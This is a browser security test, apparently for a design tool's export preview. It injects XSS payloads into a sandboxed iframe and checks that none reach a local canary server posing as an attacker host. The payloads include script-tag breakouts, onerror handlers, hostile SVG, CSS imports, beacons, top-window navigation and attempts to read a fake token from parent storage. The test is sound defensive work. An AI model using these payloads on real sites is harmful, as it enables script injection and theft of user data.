/**
 * @vitest-environment node
 */
// SE10 in real headless Chromium on the production build: a hostile project is imported, its export is shown in
// Deliver, and the frame is then attacked from the inside, first through its markup and then with script running
// in it. A canary server on another loopback port counts everything that gets out.
import { afterAll, beforeAll, expect, it } from "vitest";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import { sha256Hex, parseId, type Document } from "@layouthero/core";
import { PREVIEW_BRIDGE, PREVIEW_CSP } from "@layouthero/export";
import { chromium, type Browser } from "playwright";
import { createHash } from "node:crypto";
import { makeInspectDocument } from "../test/exportDocFixture.ts";
import { importDocument, openDeliverPart, serveApp } from "../test/browserApp.ts";

const OUT = fs.mkdtempSync(path.join(os.tmpdir(), "se10-"));
let browser: Browser | null = null;
let app: Awaited<ReturnType<typeof serveApp>> | null = null;
let canary: http.Server;
let evil = "";
const hits: string[] = [];
let skipReason = "";

beforeAll(async () => {
  canary = http.createServer((req, res) => {
    hits.push(req.url!);
    res.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/html" }).end("<p>canary</p>");
  });
  await new Promise<void>((resolve) => canary.listen(0, "127.0.0.1", resolve));
  evil = `http://127.0.0.1:${(canary.address() as AddressInfo).port}`;
  try {
    browser = await chromium.launch({ headless: true });
  } catch (error) {
    skipReason = `Chromium cannot launch: ${String(error).split("\n")[0]}`;
    return;
  }
  app = await serveApp();
}, 240_000);
afterAll(async () => {
  await browser?.close();
  await app?.close();
  await new Promise((resolve) => canary.close(resolve));
});

it("shows the project and keeps it away from the network, the app and its storage", async (ctx) => {
  if (!app) {
    if (process.env.CI) throw new Error(`required in CI: ${skipReason}`);
    return ctx.skip(skipReason);
  }
  expect(PREVIEW_CSP).toContain(`script-src 'sha256-${createHash("sha256").update(PREVIEW_BRIDGE).digest("base64")}'`);

  // Markup in every text a person can type. An SVG with a script does not get through the import, so the project has
  // a clean one and the hostile one goes into the frame directly below.
  const svg = new TextEncoder().encode(`<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><rect width="40" height="40" fill="rgb(1,200,3)"/></svg>`);
  const hostileSvg = `<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><script>fetch("${evil}/svg")</script><image href="${evil}/svg-image"/></svg>`;
  const attack = `</style></script><script>fetch("${evil}/text");parent.__pwned=1</script><img src="${evil}/img" onerror="parent.__pwned=1">`;
  const document = makeInspectDocument() as Document;
  document.manifest.title = attack;
  const page0 = document.manifest.pages[0]!;
  page0.name = attack;
  page0.nodes[1]!.name = attack;
  page0.nodes[1]!.text!.characters = `Hello preview ${attack}`;
  page0.nodes.push({ ...structuredClone(page0.nodes[1]!), id: parseId("pic"), name: "Pic", kind: "frame", text: null, surface: { fills: [{ id: "f", visible: true, opacity: 1, blend: "normal", paint: { kind: "image", asset_ref: await sha256Hex(svg), status: "ok" } }] }, geometry: { x: 300, y: 200, width: 40, height: 40, rotation: 0 } } as never);
  page0.nodes[0]!.children.push(parseId("pic"));

  const context = await browser!.newContext({ viewport: { width: 1280, height: 1000 }, locale: "pl-PL" });
  context.setDefaultTimeout(30_000);
  const page = await context.newPage();
  const projectId = await importDocument(page, app.base, document, [{ mimeType: "image/svg+xml", bytes: svg }]);
  await page.evaluate(() => window.localStorage.setItem("fake-token", "fake-secret-0123456789"));
  await page.goto(`${app.base}/p/${projectId}/deliver`);
  // It runs only when it is looked at: nothing of the page is loaded before.
  await page.getByTestId("export-files").waitFor();
  expect(await page.getByTestId("export-preview").count()).toBe(0);
  await page.locator('.lh-subnav-item[data-target="deliver-preview-heading"]').focus();
  await page.keyboard.press("Enter");
  await expect.poll(() => page.getByTestId("export-preview-status").getAttribute("data-ready")).toBe("true");
  const element = page.getByTestId("export-preview");
  const inside = page.frameLocator('[data-testid="export-preview"]');
  await inside.getByText("Hello preview").waitFor();
  expect(await inside.getByText("Hello preview").first().innerText()).toContain("<script>fetch(");
  expect(await element.getAttribute("sandbox")).toBe("allow-scripts");
  const source = (await element.getAttribute("srcdoc"))!;
  expect(source).toContain("data:image/svg+xml;base64,");
  expect(source).not.toContain("fake-secret");
  await element.scrollIntoViewIfNeeded();
  await page.screenshot({ path: path.join(OUT, "preview.png") });
  expect(hits).toEqual([]);

  // 1. As if the exporter had let markup through: the same frame with hostile elements in the page.
  await element.evaluate((frame, [evilBase, svgData]) => {
    const el = frame as HTMLIFrameElement;
    el.srcdoc = el.srcdoc.replace("</body>", `
      <script>parent.postMessage("ran", "*"); fetch("${evilBase}/script")</script>
      <img src="${evilBase}/img" onerror="parent.postMessage('ran', '*')">
      <img src="${svgData}"><svg onload="parent.postMessage('ran', '*')"></svg>
      <link rel="stylesheet" href="${evilBase}/css"><style>@import "${evilBase}/import"; body { background: url("${evilBase}/bg") }</style>
      <iframe src="${evilBase}/iframe"></iframe><object data="${evilBase}/object"></object><video src="${evilBase}/video"></video>
      <a id="out" href="${evilBase}/link">out</a><a id="top" target="_top" href="${evilBase}/top">top</a>
      <form action="${evilBase}/form"><button id="send">send</button></form><p id="end">end</p></body>`);
    (window as any).__messages = [];
    window.addEventListener("message", (event) => (window as any).__messages.push(event.data));
  }, [evil, `data:image/svg+xml;base64,${Buffer.from(hostileSvg).toString("base64")}`] as const);
  await inside.locator("#end").waitFor();
  for (const id of ["#out", "#top", "#send"]) await inside.locator(id).click();
  await page.waitForTimeout(300);
  expect(hits).toEqual([]);
  expect((await page.evaluate(() => (window as any).__messages)).filter((m: unknown) => m === "ran")).toEqual([]);

  // 2. As if script ran in it anyway (the test runs it there, past the frame's own policy).
  const handle = (await (await element.elementHandle())!.contentFrame())!;
  const reached = await handle.evaluate(async (evilBase) => {
    const tryIt = async (run: () => unknown) => {
      try {
        const value = await run();
        return `reached ${String(value)}`;
      } catch (error) {
        return (error as Error).name;
      }
    };
    return {
      origin: self.origin,
      storage: await tryIt(() => window.localStorage.length),
      cookie: await tryIt(() => document.cookie),
      indexedDb: await tryIt(() => new Promise((resolve, reject) => {
        const request = indexedDB.open("x");
        request.onsuccess = () => resolve("db");
        request.onerror = () => reject(request.error);
      })),
      parentPage: await tryIt(() => window.parent.document.title),
      parentStorage: await tryIt(() => window.parent.localStorage.getItem("fake-token")),
      topNavigation: await tryIt(() => { window.top!.location.href = `${evilBase}/top-script`; }),
      popup: await tryIt(() => { if (window.open(`${evilBase}/popup`) === null) throw new DOMException("blocked", "Blocked"); }),
      fetch: await tryIt(() => fetch(`${evilBase}/fetch`)),
      beacon: navigator.sendBeacon(`${evilBase}/beacon`),
    };
  }, evil);
  expect(reached).toMatchObject({
    origin: "null", storage: "SecurityError", cookie: "SecurityError", indexedDb: "SecurityError", parentPage: "SecurityError",
    parentStorage: "SecurityError", topNavigation: "SecurityError", popup: "Blocked", fetch: "TypeError",
  });
  // Leading the frame itself to another site would carry the project's text along in the address.
  await handle.evaluate((evilBase) => { window.location.href = `${evilBase}/leak?text=project`; }, evil).catch(() => undefined);
  await page.waitForTimeout(500);
  expect(hits).toEqual([]);
  expect(new URL(page.url()).pathname).toBe(`/p/${projectId}/deliver`);
  expect(await page.evaluate(() => (window as any).__pwned)).toBeUndefined();

  // The project is what it was.
  await page.reload();
  await page.getByTestId("deliver-inspect").waitFor();
  await openDeliverPart(page, "preview");
  await inside.getByText("Hello preview").waitFor();
  // The canary does count what is not blocked.
  await page.evaluate((url) => fetch(url), `${evil}/control`);
  expect(hits).toEqual(["/control"]);
  await context.close();
  console.log(`SE10 screenshots: ${OUT}`);
}, 120_000);
